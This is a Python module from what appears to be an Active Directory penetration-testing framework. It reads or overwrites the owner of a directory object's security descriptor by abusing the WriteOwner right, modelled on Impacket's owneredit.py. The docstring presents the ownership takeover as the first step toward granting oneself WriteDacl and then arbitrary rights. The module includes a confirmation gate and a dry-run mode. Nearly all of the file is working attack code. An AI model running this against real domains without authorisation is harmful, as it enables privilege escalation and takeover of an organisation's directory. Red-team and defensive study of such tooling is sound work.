"""rpc.owner-edit — read or overwrite the OwnerSid of a principal's
nTSecurityDescriptor by abusing WriteOwner (DESIGN.md §5.6 "ACL abuse").
Mirrors Impacket's owneredit.py — the "rpc" group name reflects the same
ACL-abuse lineage as rpc.set-password/add-member, even though this writes
over LDAPS too, not real RPC (see proto/rpc_client.py for the module that
speaks real SAMR/LSARPC/SRVSVC over DCE/RPC).

Taking ownership is usually step one of a longer chain (WriteOwner lets you
grant yourself WriteDacl next, then anything you want from there), so
--action defaults to "read" rather than "write" — same default as
owneredit.py.

STATE_CHANGING: --action write actually writes nTSecurityDescriptor, so the
whole module goes through the engine's confirmation gate (DESIGN.md §8.2)
like every other write action, even for --action read (impact is a
module-level property, not conditioned on params — DESIGN.md §8.2's gate
only ever looks at Module.impact). Requires an encrypted LDAP channel
(connect(use_ssl=True)) for the write, same as rpc.set-password.
"""
from __future__ import annotations

import click

from froot.core.module import Finding, Impact, Module, ModuleContext, ModuleResult, Phase
from froot.core.registry import default_registry
from froot.domains.ad.proto.ldap_client import LdapClient


class OwnerEditModule(Module):
    id = "rpc.owner-edit"
    phase = Phase.ACCESS
    attack_ids = ("T1222",)
    impact = Impact.STATE_CHANGING
    summary = "Read or overwrite a principal's OwnerSid by abusing WriteOwner"
    mirrors = "Impacket owneredit.py"
    requires = ("LDAP_REACHABLE", "VALID_CREDENTIAL")
    options = (
        (("--target",), {"required": True, "help": "object whose owner to read/edit (sAMAccountName or DN)"}),
        (("--new-owner",), {"default": None, "help": "new owner (sAMAccountName, DN, or SID) — required for --action write"}),
        (("--action",), {"default": "read", "type": click.Choice(["read", "write"]), "help": "read or overwrite the owner (default read)"}),
    )

    def help_text(self) -> str:
        return super().help_text().replace(f"froot {self.phase.value} ", "froot rpc ", 1)

    def _resolve_dn(self, client: LdapClient, principal: str) -> str:
        return principal if "=" in principal else client.resolve_dn(principal)

    def run(self, ctx: ModuleContext) -> ModuleResult:
        target = ctx.require_target()
        action = ctx.params["action"]
        new_owner = ctx.params["new_owner"]

        if action == "write" and not new_owner:
            return ModuleResult(findings=[Finding(summary="--new-owner is required with --action write")])

        client = LdapClient(target, ctx.auth).connect(use_ssl=(action == "write"))
        try:
            dn = self._resolve_dn(client, ctx.params["target"])
            current_owner = client.get_owner_sid(dn)
            findings = [Finding(summary=f"current owner of '{dn}': {current_owner}", data={"dn": dn, "owner_sid": current_owner})]

            if action == "write":
                new_owner_sid = client.resolve_sid(new_owner)
                client.set_owner(dn, new_owner_sid)
                findings.append(
                    Finding(
                        summary=f"set owner of '{dn}' to {new_owner_sid}", severity="high",
                        data={"dn": dn, "new_owner_sid": new_owner_sid},
                    )
                )
        finally:
            client.close()

        return ModuleResult(findings=findings)

    def dry_run(self, ctx: ModuleContext) -> ModuleResult:
        target = ctx.require_target()
        action = ctx.params["action"]
        new_owner = ctx.params["new_owner"]

        if action == "write" and not new_owner:
            return ModuleResult(findings=[Finding(summary="--new-owner is required with --action write")])

        # Reading the current owner is itself non-destructive — plain LDAP
        # is enough here even though the real write (run()) needs LDAPS.
        client = LdapClient(target, ctx.auth).connect()
        try:
            dn = self._resolve_dn(client, ctx.params["target"])
            current_owner = client.get_owner_sid(dn)
        finally:
            client.close()

        if action == "read":
            return ModuleResult(findings=[Finding(summary=f"would read the owner of '{dn}' (currently {current_owner}; no write performed)")])
        return ModuleResult(
            findings=[
                Finding(
                    summary=f"would overwrite the owner of '{dn}' (currently {current_owner}) with "
                            f"'{new_owner}' over LDAPS (no write performed)"
                )
            ]
        )


default_registry.register(OwnerEditModule())
